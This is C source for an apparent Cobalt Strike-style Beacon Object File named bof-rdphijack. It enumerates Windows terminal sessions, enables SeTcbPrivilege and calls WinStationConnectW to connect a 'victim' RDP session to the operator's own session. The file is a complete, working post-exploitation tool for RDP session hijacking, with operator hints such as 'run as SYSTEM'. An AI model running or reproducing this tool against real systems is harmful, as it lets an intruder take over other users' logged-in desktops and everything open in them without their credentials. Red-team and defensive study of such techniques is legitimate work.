/*
 * bof-rdphijack [target-session] [source-session]
 *
 * List RDP/console sessions and, when both IDs are supplied, connect the
 * target (victim) session to your source session with
 * winsta!WinStationConnectW.  With no target only the session table is
 * printed.
 *
 * This is the primitive behind "tscon <target> /dest:<source>" session
 * hijacking.  It normally needs SYSTEM; it does not recover passwords.  The
 * source session is not defaulted because a SYSTEM agent usually lives in
 * session 0, which is never the operator's desktop.  Validating both session
 * IDs with WinStationNameFromLogonIdW produces a clearer error than a bare
 * access-denied.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

typedef BOOLEAN (WINAPI *P_WinStationNameFromLogonIdW)(HANDLE, ULONG, PWSTR);
typedef BOOLEAN (WINAPI *P_WinStationConnectW)(HANDLE, ULONG, ULONG, PWSTR, BOOLEAN);
typedef HANDLE  (WINAPI *P_WinStationOpenServerW)(PWSTR);
typedef HANDLE  (WINAPI *P_WinStationCloseServer)(HANDLE);

static void enable_tcb(void)
{
    HANDLE tok = NULL;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!ADVAPI32$OpenProcessToken(KERNEL32$GetCurrentProcess(),
                                   TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return;
    if (ADVAPI32$LookupPrivilegeValueA(NULL, "SeTcbPrivilege", &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ADVAPI32$AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), NULL, NULL);
    }
    KERNEL32$CloseHandle(tok);
}

static const char *state_name(WTS_CONNECTSTATE_CLASS s)
{
    switch (s) {
    case WTSActive:       return "Active";
    case WTSConnected:    return "Connected";
    case WTSConnectQuery: return "ConnectQuery";
    case WTSShadow:       return "Shadow";
    case WTSDisconnected: return "Disconnected";
    case WTSIdle:         return "Idle";
    case WTSListen:       return "Listen";
    case WTSReset:        return "Reset";
    case WTSDown:         return "Down";
    case WTSInit:         return "Init";
    }
    return "?";
}

static void session_user(DWORD session, char *out, int outsz)
{
    LPSTR buf = NULL;
    DWORD bytes = 0;
    out[0] = 0;
    if (WTSAPI32$WTSQuerySessionInformationA(WTS_CURRENT_SERVER_HANDLE, session,
            WTSUserName, &buf, &bytes) && buf) {
        bof_strncpy(out, buf, outsz);
        WTSAPI32$WTSFreeMemory(buf);
    }
}

void go(char *args, int alen)
{
    datap parser;
    char *tp = "", *sp = "";
    int tlen = 0, slen = 0;
    int target = -1, source = -1;
    PWTS_SESSION_INFOA sessions = NULL;
    DWORD count = 0, i;

    BeaconDataParse(&parser, args, alen);
    tp = BeaconDataExtract(&parser, &tlen);
    sp = BeaconDataExtract(&parser, &slen);
    if (tp && tp[0]) target = bof_atoi(tp);
    if (sp && sp[0]) source = bof_atoi(sp);

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ WTS sessions ================\n");
    if (!WTSAPI32$WTSEnumerateSessionsA(WTS_CURRENT_SERVER_HANDLE, 0, 1,
                                        &sessions, &count)) {
        bof_error_win32("WTSEnumerateSessions", KERNEL32$GetLastError(),
                        "cannot enumerate terminal sessions");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "  %-6s %-12s %s\n", "ID", "State", "User");
    for (i = 0; i < count; i++) {
        char user[128];
        session_user(sessions[i].SessionId, user, sizeof(user));
        BeaconPrintf(CALLBACK_OUTPUT, "  %-6lu %-12s %s\n",
                     (unsigned long)sessions[i].SessionId,
                     state_name(sessions[i].State),
                     user[0] ? user : "-");
    }
    WTSAPI32$WTSFreeMemory(sessions);

    if (target < 0) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "\n[*] pass a target session ID to redirect this session to it\n");
        return;
    }
    if (source < 0) {
        BeaconPrintf(CALLBACK_ERROR,
                     "provide both IDs: rdphijack <target-session> <your-session>\n");
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] target = victim session to hijack, source = the session\n"
                     "    your RDP/console client is attached to (not session 0)\n");
        return;
    }

    {
        HMODULE winsta = KERNEL32$LoadLibraryA("winsta.dll");
        P_WinStationNameFromLogonIdW name_from_id = NULL;
        P_WinStationConnectW connect_w = NULL;
        FARPROC fp;

        if (!winsta) {
            bof_error_win32("LoadLibrary(winsta.dll)", KERNEL32$GetLastError(),
                            "the terminal-services API is unavailable");
            return;
        }
        fp = KERNEL32$GetProcAddress(winsta, "WinStationNameFromLogonIdW");
        bof_memcpy(&name_from_id, &fp, sizeof(fp));
        fp = KERNEL32$GetProcAddress(winsta, "WinStationConnectW");
        bof_memcpy(&connect_w, &fp, sizeof(fp));
        if (!connect_w) {
            bof_error_text("resolve WinStationConnectW",
                           "winsta.dll does not export the connect API");
            return;
        }

        enable_tcb();
        {
            wchar_t wname[64];
            if (name_from_id) {
                bof_memzero(wname, sizeof(wname));
                if (!name_from_id(NULL, (ULONG)source, wname)) {
                    bof_error_win32("WinStationNameFromLogonId(source)",
                                    KERNEL32$GetLastError(),
                                    "source session ID is not valid");
                    return;
                }
                bof_memzero(wname, sizeof(wname));
                if (!name_from_id(NULL, (ULONG)target, wname)) {
                    bof_error_win32("WinStationNameFromLogonId(target)",
                                    KERNEL32$GetLastError(),
                                    "target session ID is not valid");
                    return;
                }
            }
        }

        BeaconPrintf(CALLBACK_OUTPUT,
                     "\n[*] WinStationConnectW: hijack session %d into session %d\n",
                     target, source);
        if (connect_w(NULL, (ULONG)target, (ULONG)source, L"", TRUE)) {
            BeaconPrintf(CALLBACK_OUTPUT, "[+] session redirect completed\n");
        } else {
            DWORD err = KERNEL32$GetLastError();
            bof_error_win32("WinStationConnectW", err,
                            "requires SYSTEM, an active target session and a valid source session");
            if (err == 5)
                bof_error_context("hint", "access denied; run as SYSTEM");
            else if (err == 2250)
                bof_error_context("hint",
                                  "check that the target session is active");
        }
    }
}
